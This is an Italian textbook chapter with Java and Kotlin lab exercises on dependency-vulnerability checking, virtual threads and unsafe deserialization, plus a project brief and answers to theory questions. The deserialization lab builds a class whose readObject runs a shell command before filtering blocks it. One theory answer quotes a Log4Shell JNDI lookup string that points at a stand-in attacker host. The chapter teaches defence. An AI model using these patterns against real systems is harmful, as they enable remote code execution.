## !Laboratorio di programmazione

### Un controllo delle dipendenze vulnerabili

<p class="esercizio"><span class="lang">Java</span><span class="liv">◆◆</span> Confronta un inventario di dipendenze (progetto, libreria, versione) con un elenco di vulnerabilità note, ciascuna valida per un intervallo di versioni, e produci un rapporto ordinato per gravità, il numero di vulnerabilità per progetto e la versione minima sicura di ogni libreria.</p>

È, in miniatura, ciò che fanno OWASP Dependency-Check, Dependabot e gli altri strumenti di analisi della composizione del software. Le versioni sono un record che implementa `Comparable` con un `Comparator` costruito per composizione; le vulnerabilità sono record con un metodo; il rapporto è costruito con gli stream e i collettori. I dati sono reali ma semplificati: per esempio CVE-2017-5638 riguardava anche la serie 2.5 di Struts.

```java
import java.util.Comparator;
import java.util.List;
import java.util.Map;
import java.util.TreeMap;
import java.util.stream.Collectors;

/** Confronta l'inventario delle dipendenze con un elenco di vulnerabilità note. */
public class ControlloDipendenze {

    /** Versione semantica MAGGIORE.MINORE.CORREZIONE, confrontabile. */
    record Versione(int maggiore, int minore, int correzione)
            implements Comparable<Versione> {
        static Versione di(String testo) {
            String[] p = testo.split("\\.");
            if (p.length != 3)
                throw new IllegalArgumentException("versione non valida: " + testo);
            return new Versione(Integer.parseInt(p[0]), Integer.parseInt(p[1]),
                                Integer.parseInt(p[2]));
        }

        private static final Comparator<Versione> ORDINE = Comparator
            .comparingInt(Versione::maggiore)
            .thenComparingInt(Versione::minore)
            .thenComparingInt(Versione::correzione);

        @Override
        public int compareTo(Versione altra) { return ORDINE.compare(this, altra); }

        @Override
        public String toString() {
            return maggiore + "." + minore + "." + correzione;
        }
    }

    record Dipendenza(String progetto, String libreria, Versione versione) {}

    /** Vulnerabile se introdotta <= versione < corretta. */
    record Vulnerabilita(String id, String libreria, Versione introdotta,
                         Versione corretta, double punteggio) {
        boolean colpisce(Dipendenza d) {
            return d.libreria().equals(libreria)
                && d.versione().compareTo(introdotta) >= 0
                && d.versione().compareTo(corretta) < 0;
        }
    }

    record Esito(Dipendenza dipendenza, Vulnerabilita vulnerabilita) {}

    public static void main(String[] args) {
        List<Dipendenza> inventario = List.of(
            new Dipendenza("portale", "log4j-core", Versione.di("2.14.1")),
            new Dipendenza("portale", "jackson-databind", Versione.di("2.17.0")),
            new Dipendenza("gestionale", "log4j-core", Versione.di("2.17.1")),
            new Dipendenza("gestionale", "struts2-core", Versione.di("2.3.31")),
            new Dipendenza("app-interna", "commons-text", Versione.di("1.9.0")),
            new Dipendenza("app-interna", "log4j-core", Versione.di("2.0.0")));

        List<Vulnerabilita> note = List.of(
            new Vulnerabilita("CVE-2021-44228", "log4j-core",
                              Versione.di("2.0.0"), Versione.di("2.15.0"), 10.0),
            new Vulnerabilita("CVE-2021-45046", "log4j-core",
                              Versione.di("2.0.0"), Versione.di("2.16.0"), 9.0),
            new Vulnerabilita("CVE-2017-5638", "struts2-core",
                              Versione.di("2.3.5"), Versione.di("2.3.32"), 10.0),
            new Vulnerabilita("CVE-2022-42889", "commons-text",
                              Versione.di("1.5.0"), Versione.di("1.10.0"), 9.8));

        List<Esito> esiti = inventario.stream()
            .flatMap(d -> note.stream().filter(v -> v.colpisce(d))
                                       .map(v -> new Esito(d, v)))
            .sorted(Comparator
                .comparingDouble((Esito e) -> e.vulnerabilita().punteggio())
                .reversed()
                .thenComparing(e -> e.dipendenza().progetto()))
            .toList();

        esiti.forEach(e -> System.out.printf("%-5.1f %-15s %-12s %-17s %s%n",
            e.vulnerabilita().punteggio(), e.vulnerabilita().id(),
            e.dipendenza().progetto(), e.dipendenza().libreria(),
            e.dipendenza().versione()));

        Map<String, Long> perProgetto = esiti.stream()
            .collect(Collectors.groupingBy(e -> e.dipendenza().progetto(),
                                           TreeMap::new, Collectors.counting()));
        System.out.println("vulnerabilità per progetto: " + perProgetto);

        Map<String, Versione> minimaSicura = note.stream()
            .collect(Collectors.toMap(Vulnerabilita::libreria,
                                      Vulnerabilita::corretta,
                                      (a, b) -> a.compareTo(b) >= 0 ? a : b,
                                      TreeMap::new));
        System.out.println("versione minima sicura: " + minimaSicura);
    }
}
```

```text
$ java ControlloDipendenze.java
10.0  CVE-2021-44228  app-interna  log4j-core        2.0.0
10.0  CVE-2017-5638   gestionale   struts2-core      2.3.31
10.0  CVE-2021-44228  portale      log4j-core        2.14.1
9.8   CVE-2022-42889  app-interna  commons-text      1.9.0
9.0   CVE-2021-45046  app-interna  log4j-core        2.0.0
9.0   CVE-2021-45046  portale      log4j-core        2.14.1
vulnerabilità per progetto: {app-interna=3, gestionale=1, portale=2}
versione minima sicura: {commons-text=1.10.0, log4j-core=2.16.0, struts2-core=2.3.32}
```

Il progetto "gestionale", che usa Log4j 2.17.1, non compare tra quelli colpiti da Log4Shell: è il risultato di un aggiornamento fatto in tempo. Estensioni: leggere l'inventario dal file JSON di una SBOM in formato CycloneDX; gestire le versioni con suffissi come `-beta9` o `-RC1`; produrre il rapporto in HTML.

### Lo stesso programma in Kotlin

<p class="esercizio"><span class="lang">Kotlin</span><span class="liv">◆◆</span> Riscrivi in Kotlin il controllo delle dipendenze e confronta lunghezza e leggibilità delle due versioni.</p>

```kotlin
// Dipendenze.kt - lo stesso controllo delle dipendenze, in Kotlin

data class Versione(val maggiore: Int, val minore: Int, val correzione: Int) :
    Comparable<Versione> {
    override fun compareTo(other: Versione) =
        compareValuesBy(this, other, { it.maggiore }, { it.minore },
                        { it.correzione })

    override fun toString() = "$maggiore.$minore.$correzione"

    companion object {
        fun di(testo: String): Versione {
            val p = testo.split(".").map {
                it.toIntOrNull() ?: throw IllegalArgumentException(testo)
            }
            require(p.size == 3) { "servono tre numeri: $testo" }
            return Versione(p[0], p[1], p[2])
        }
    }
}

// funzione di estensione: rende leggibile la costruzione dei dati
val String.v get() = Versione.di(this)

data class Dipendenza(val progetto: String, val libreria: String,
                      val versione: Versione)

data class Vulnerabilita(
    val id: String, val libreria: String,
    val introdotta: Versione, val corretta: Versione, val punteggio: Double,
) {
    fun colpisce(d: Dipendenza) =
        d.libreria == libreria && d.versione >= introdotta && d.versione < corretta
}

fun main() {
    val inventario = listOf(
        Dipendenza("portale", "log4j-core", "2.14.1".v),
        Dipendenza("portale", "jackson-databind", "2.17.0".v),
        Dipendenza("gestionale", "log4j-core", "2.17.1".v),
        Dipendenza("gestionale", "struts2-core", "2.3.31".v),
        Dipendenza("app-interna", "commons-text", "1.9.0".v),
        Dipendenza("app-interna", "log4j-core", "2.0.0".v),
    )
    val note = listOf(
        Vulnerabilita("CVE-2021-44228", "log4j-core", "2.0.0".v, "2.15.0".v, 10.0),
        Vulnerabilita("CVE-2021-45046", "log4j-core", "2.0.0".v, "2.16.0".v, 9.0),
        Vulnerabilita("CVE-2017-5638", "struts2-core", "2.3.5".v, "2.3.32".v, 10.0),
        Vulnerabilita("CVE-2022-42889", "commons-text", "1.5.0".v, "1.10.0".v, 9.8),
    )

    val esiti = inventario
        .flatMap { d -> note.filter { it.colpisce(d) }.map { d to it } }
        .sortedWith(compareByDescending<Pair<Dipendenza, Vulnerabilita>> {
            it.second.punteggio
        }.thenBy { it.first.progetto })

    for ((d, v) in esiti)
        println("%-5.1f %-15s %-12s %-17s %s".format(
            v.punteggio, v.id, d.progetto, d.libreria, d.versione))

    println("vulnerabilità per progetto: " +
            esiti.groupingBy { it.first.progetto }.eachCount().toSortedMap())
    println("versione minima sicura: " +
            note.groupBy { it.libreria }
                .mapValues { (_, vs) -> vs.maxOf { it.corretta } }
                .toSortedMap())
}
```

```text
$ kotlinc Dipendenze.kt -include-runtime -d dipendenze.jar
$ java -jar dipendenze.jar
```

L'output è identico a quello della versione Java, con 68 righe contro 94. Le differenze più evidenti sono le data class con il confronto costruito da `compareValuesBy`, la funzione di estensione `String.v` che rende leggibile la costruzione dei dati, le coppie (`d to it`) con la scomposizione nel ciclo `for`, e le funzioni della libreria standard come `groupingBy`, `eachCount` e `maxOf`, che sostituiscono i collettori. La validazione della versione usa `require` e l'operatore Elvis per trasformare un numero non valido in un'eccezione, senza ricorrere a `!!`.

### Thread di sistema e thread virtuali

<p class="esercizio"><span class="lang">Java</span><span class="liv">◆◆</span> Esegui 10 000 compiti che attendono 100 ms ciascuno, simulando richieste a un database o a un servizio remoto, prima con un pool di 200 thread di sistema e poi con i thread virtuali, e confronta i tempi.</p>

```java
import java.time.Duration;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.atomic.AtomicInteger;

/** 10 000 richieste "lente" (100 ms ciascuna) con thread di sistema e virtuali. */
public class ThreadVirtuali {
    static final int RICHIESTE = 10_000;

    static long esegui(ExecutorService executor) throws Exception {
        AtomicInteger completate = new AtomicInteger();
        long inizio = System.nanoTime();
        try (executor) {                                  // Java 19+: close() attende
            for (int i = 0; i < RICHIESTE; i++)
                executor.submit(() -> {
                    Thread.sleep(Duration.ofMillis(100)); // simula una query o una
                    completate.incrementAndGet();         // chiamata di rete
                    return null;
                });
        }
        if (completate.get() != RICHIESTE)
            throw new IllegalStateException("richieste perse");
        return (System.nanoTime() - inizio) / 1_000_000;
    }

    public static void main(String[] args) throws Exception {
        System.out.printf("200 thread di sistema: %6d ms%n",
                          esegui(Executors.newFixedThreadPool(200)));
        System.out.printf("thread virtuali:       %6d ms%n",
                          esegui(Executors.newVirtualThreadPerTaskExecutor()));
        Thread t = Thread.ofVirtual().unstarted(() -> {});
        System.out.println("un thread virtuale: " + t);
    }
}
```

```text
$ java ThreadVirtuali.java
200 thread di sistema:   5031 ms
thread virtuali:          202 ms
un thread virtuale: VirtualThread[#10222]/new
```

Con 200 thread di sistema le richieste vengono servite a gruppi di 200, e servono 50 turni da 100 ms. Con i thread virtuali tutte le 10 000 attese si sovrappongono, perché un thread virtuale in attesa non occupa un thread di sistema. Il codice dei compiti è identico: cambia una sola riga. I thread virtuali non accelerano invece il calcolo puro, che resta limitato dal numero di core, e vanno usati con attenzione con i blocchi `synchronized` che contengono operazioni bloccanti, che fino a Java 23 bloccano anche il thread di sistema sottostante (*pinning*).

Estensioni: portare il numero di compiti a un milione e osservare la memoria usata con `jconsole`; provare un pool di 10 000 thread di sistema; scrivere la versione Kotlin con le coroutine e `delay`.

### Il pericolo della deserializzazione

<p class="esercizio"><span class="lang">Java</span><span class="liv">◆◆◆</span> Dimostra che la deserializzazione Java esegue codice prima che il programma possa controllare il tipo dell'oggetto, e blocca l'attacco con un filtro di deserializzazione.</p>

La classe `Promemoria` gioca il ruolo di una classe di libreria con un metodo `readObject` pericoloso: nella realtà nessuna classe esegue direttamente un comando, ma le *gadget chain* ottengono lo stesso effetto concatenando metodi di classi diverse. Il filtro ammette solo le classi elencate, limita profondità e dimensione degli array e rifiuta tutto il resto (`!*`).

```java
import java.io.*;
import java.util.ArrayList;

/** Perché deserializzare dati non fidati è pericoloso, e come filtrarli. */
public class Deserializza {

    /** Classe "innocua" presente nel classpath: il suo readObject esegue un comando.
        Nelle librerie reali il comportamento pericoloso è nascosto in catene di
        chiamate tra classi diverse (gadget chain). */
    static class Promemoria implements Serializable {
        private static final long serialVersionUID = 1L;
        String comando;

        private void readObject(ObjectInputStream in)
                throws IOException, ClassNotFoundException {
            in.defaultReadObject();
            System.out.println("  [readObject] eseguo: " + comando);
            try {
                new ProcessBuilder("sh", "-c", comando).inheritIO().start().waitFor();
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
            }
        }
    }

    static Object leggi(byte[] dati, ObjectInputFilter filtro) throws Exception {
        try (var in = new ObjectInputStream(new ByteArrayInputStream(dati))) {
            if (filtro != null)
                in.setObjectInputFilter(filtro);
            return in.readObject();
        }
    }

    public static void main(String[] args) throws Exception {
        // l'"attaccante" prepara un oggetto e lo serializza
        var p = new Promemoria();
        p.comando = "echo comando eseguito come $(whoami)";
        var lista = new ArrayList<Object>();
        lista.add("un dato qualsiasi");
        lista.add(p);
        var buffer = new ByteArrayOutputStream();
        try (var out = new ObjectOutputStream(buffer)) {
            out.writeObject(lista);
        }
        byte[] dati = buffer.toByteArray();

        System.out.println("1. deserializzazione senza filtro:");
        // il comando viene eseguito dentro readObject, prima che il programma
        // possa controllare il tipo dell'oggetto ottenuto
        Object o = leggi(dati, null);
        System.out.println("  ottenuto: " + o.getClass().getSimpleName());
        System.out.println("2. con un filtro che ammette solo classi note:");
        var filtro = ObjectInputFilter.Config.createFilter(
            "java.util.ArrayList;java.lang.String;maxdepth=5;maxarray=1000;!*");
        try {
            leggi(dati, filtro);
        } catch (InvalidClassException e) {
            System.out.println("  rifiutato: " + e.getMessage());
        }
    }
}
```

```text
$ java Deserializza.java
1. deserializzazione senza filtro:
  [readObject] eseguo: echo comando eseguito come $(whoami)
comando eseguito come root
  ottenuto: ArrayList
2. con un filtro che ammette solo classi note:
  rifiutato: filter status: REJECTED
```

L'esempio mostra perché il controllo del tipo dopo `readObject` non serve a nulla: il comando è già stato eseguito quando il programma riceve l'`ArrayList`. Il filtro, invece, interviene durante la lettura, prima di creare l'oggetto della classe non ammessa. Lo stesso filtro si può impostare per l'intera JVM con la proprietà `jdk.serialFilter`, senza modificare il codice delle applicazioni. Estensioni: sostituire la serializzazione nativa con JSON (libreria Jackson senza tipizzazione polimorfica) e verificare che l'attacco non sia più possibile; leggere il codice della catena CommonsCollections1 di ysoserial e descriverne i passaggi.

## !Progetto del capitolo

!!! progetto "Progetto: un servizio REST sicuro per la gestione dei prestiti"
    **Obiettivo.** Realizzare in Java 21 o in Kotlin, con Spring Boot o con Ktor, un servizio web per la gestione dei prestiti di una biblioteca scolastica, seguendo le pratiche di sicurezza dell'ecosistema.

    **Requisiti funzionali.**

    1. Risorse REST per libri, utenti e prestiti, con le operazioni di creazione, lettura, modifica e cancellazione e la ricerca per titolo e autore.
    2. Regole di dominio: massimo tre prestiti contemporanei per utente, durata di trenta giorni, elenco dei ritardatari.
    3. Persistenza su database relazionale (PostgreSQL o H2) con query parametrizzate tramite JPA o jOOQ.
    4. Autenticazione con password memorizzate con un hash lento (bcrypt o Argon2) e due ruoli, bibliotecario e studente, con autorizzazione verificata su ogni risorsa (capitolo 28).
    5. Modello dei dati con record (o data class) e stati del prestito rappresentati con una gerarchia sigillata.

    **Requisiti di qualità.** Progetto Maven o Gradle; test unitari con JUnit 5 e test di integrazione sul database; copertura di almeno il 70%; analisi statica con SpotBugs (Java) o detekt (Kotlin); SBOM in formato CycloneDX generata dalla build e verifica delle dipendenze con OWASP Dependency-Check senza vulnerabilità di gravità alta.

    **Collegamento con la sicurezza.** Una relazione che dimostri con test automatici la resistenza a iniezione SQL, accesso ai prestiti di altri utenti (IDOR, capitolo 30), enumerazione degli utenti al login e invio di JSON con tipi inattesi, e che descriva la procedura per aggiornare una dipendenza vulnerabile.

    **Valutazione suggerita.** Funzionalità (30%), sicurezza (30%), test e qualità (25%), relazione (15%).

## !Soluzioni degli esercizi di teoria

1. Un programma compilato una volta gira su qualsiasi sistema operativo e processore. Lo rende possibile la JVM: il compilatore produce bytecode indipendente dalla piattaforma, e ogni piattaforma ha la propria JVM che lo esegue.
2. All'inizio il bytecode viene interpretato; il JIT compila e ottimizza solo i metodi usati spesso, dopo averne osservato il comportamento. Può quindi usare informazioni raccolte durante l'esecuzione: quali rami vengono presi, quali tipi arrivano davvero a una chiamata virtuale (per trasformarla in una chiamata diretta o espanderla), quali oggetti non sfuggono a un metodo (per allocarli sullo stack).
3. `-2147483648` (l'overflow degli interi è definito e riparte dal minimo); `false` (due oggetti diversi: `==` confronta le identità); `false`, perché 1000 è fuori dalla cache degli `Integer` (da −128 a 127) e l'autoboxing crea due oggetti diversi.
4. I due punti, uguali per `equals`, hanno quasi certamente `hashCode` diversi e finiscono in secchi diversi: l'insieme li contiene entrambi, e `contains` può non trovare un punto uguale a uno presente. Si ridefiniscono sempre insieme, generandoli con l'IDE o, meglio, usando un `record`, che li genera in modo coerente.
5. Il compilatore controlla i parametri di tipo e poi li elimina dal bytecode, sostituendoli con il loro limite (di solito `Object`) e inserendo i cast necessari. Durante l'esecuzione `T` non esiste, quindi la JVM non saprebbe di che tipo creare l'array; si passa un `Class<T>` o una funzione di creazione, oppure si usa una `List<T>`.
6. `parole.stream().collect(Collectors.groupingBy(String::length, TreeMap::new, Collectors.collectingAndThen(Collectors.toList(), l -> l.stream().sorted().toList())))`, oppure, più semplicemente, ordinando prima: `parole.stream().sorted().collect(Collectors.groupingBy(String::length))`.
7. Le eccezioni controllate devono essere dichiarate con `throws` e gestite dal chiamante, che il compilatore obbliga a farlo; quelle non controllate no. Critiche: rendono rigide le interfacce (aggiungere un'eccezione cambia la firma di tutti i chiamanti), non si combinano bene con le lambda e gli stream, e spingono a catturarle e ignorarle.
8. Con 200 thread solo 200 compiti alla volta possono essere in attesa: servono 10 000 / 200 = 50 turni da 100 ms, cioè 5 secondi. Un thread virtuale in attesa libera il thread di sistema, e le 10 000 attese procedono insieme. Non aiutano per il calcolo intensivo, limitato dai core, né quando l'attesa avviene tenendo un lock che blocca anche il thread di sistema.
9. `String` non può contenere `null`, `String?` sì e va controllato prima dell'uso. `?.` chiama il metodo solo se l'oggetto non è nullo, altrimenti restituisce `null`; `?:` fornisce un valore alternativo quando l'espressione a sinistra è `null`; `!!` converte in tipo non nullo e solleva `NullPointerException` se il valore è `null`.
10. `data class Prodotto(val nome: String, val prezzo: Double)`. Per il denaro sarebbe ancora meglio `BigDecimal`, o un intero in centesimi, invece di `Double`.
11. Ogni coroutine è avviata in un ambito che non termina finché non sono terminate tutte le sue figlie; se una figlia fallisce, le altre vengono annullate e l'errore si propaga al genitore. Risolve il problema dei thread "lanciati e dimenticati", che continuano a lavorare quando il loro risultato non serve più, o falliscono senza che nessuno se ne accorga.
12. Log4j interpretava le espressioni `${...}` contenute nei messaggi, comprese le ricerche JNDI come `${jndi:ldap://attaccante/x}`. Registrando un messaggio contenente quella stringa, il server contattava il server LDAP dell'attaccante, che rispondeva indicando una classe Java da scaricare ed eseguire. Poiché le applicazioni registrano abitualmente dati forniti dagli utenti (intestazioni HTTP, nomi utente, parametri), bastava inviare la stringa in uno di quei campi.
13. Il codice pericoloso viene eseguito durante la ricostruzione dell'oggetto, nei metodi `readObject` e simili delle classi indicate nei dati, prima che `readObject` restituisca il risultato al programma. Il controllo del tipo arriva troppo tardi; serve un filtro che rifiuti le classi non ammesse durante la lettura, o meglio un formato di soli dati.
14. Iniezione SQL per concatenazione: si usa `PreparedStatement` con `?` e `setString`. Token prevedibile: `java.util.Random` ha uno stato di 48 bit ricostruibile da poche uscite; si usa `SecureRandom` con almeno 128 bit. `Cipher.getInstance("AES")` sceglie la modalità ECB, che non nasconde le ripetizioni nel testo in chiaro e non garantisce l'integrità; si usa `"AES/GCM/NoPadding"` con un nonce unico per ogni messaggio.

## !Per l'insegnante

!!! aula "Suggerimenti per le lezioni"
    - **Tempi**: circa 28 ore: piattaforma e tipi (4 ore), classi, interfacce, record e sigillate (6 ore), generici, collezioni e stream (6 ore), eccezioni e concorrenza (4 ore), Kotlin (5 ore), sicurezza (3 ore), più il laboratorio.
    - **Java moderno da subito**: con Java 25 un programma può iniziare con un semplice `void main()` senza classe né `static` (le *compact source files*), riducendo la "cerimonia" che spaventa i principianti; record, `var` e `List.of` vanno usati fin dall'inizio.
    - **Un IDE vero**: IntelliJ IDEA Community o Android Studio mostrano gli avvisi, propongono le conversioni a stream e a record e traducono automaticamente il codice Java in Kotlin, uno strumento didattico eccellente per il confronto tra i due linguaggi.
    - **Il caso Log4Shell**: ricostruirlo in laboratorio con un'applicazione vulnerabile in un container isolato, con i materiali didattici pubblici disponibili, è una lezione di sicurezza memorabile, da svolgere solo in ambienti controllati.
    - **Errori comuni**: confrontare stringhe con `==`; ridefinire `equals` senza `hashCode`; catturare `Exception` e ignorarla; modificare una collezione mentre la si scorre (`ConcurrentModificationException`); in Kotlin, abusare di `!!` e di `lateinit`.
    - **Verifica**: esercizi 1–7, 9 e 10 per lo scritto; 8 e 11–14 per l'orale; il progetto come valutazione del modulo, in gruppi di due o tre.

## !Letture consigliate

- J. Bloch, *Effective Java*, 3ª edizione, Addison-Wesley. Il riferimento sul buon Java.
- C. S. Horstmann, *Core Java*, 13ª edizione, Pearson. Il manuale completo.
- D. Jemerov, S. Isakova e altri, *Kotlin in Action*, 2ª edizione, Manning.
- La documentazione ufficiale di Kotlin (kotlinlang.org), con il corso interattivo *Kotlin Koans*.
- OWASP, *Deserialization Cheat Sheet* e *Java Security Cheat Sheets* e il rapporto del CISA Cyber Safety Review Board su Log4j (2022).

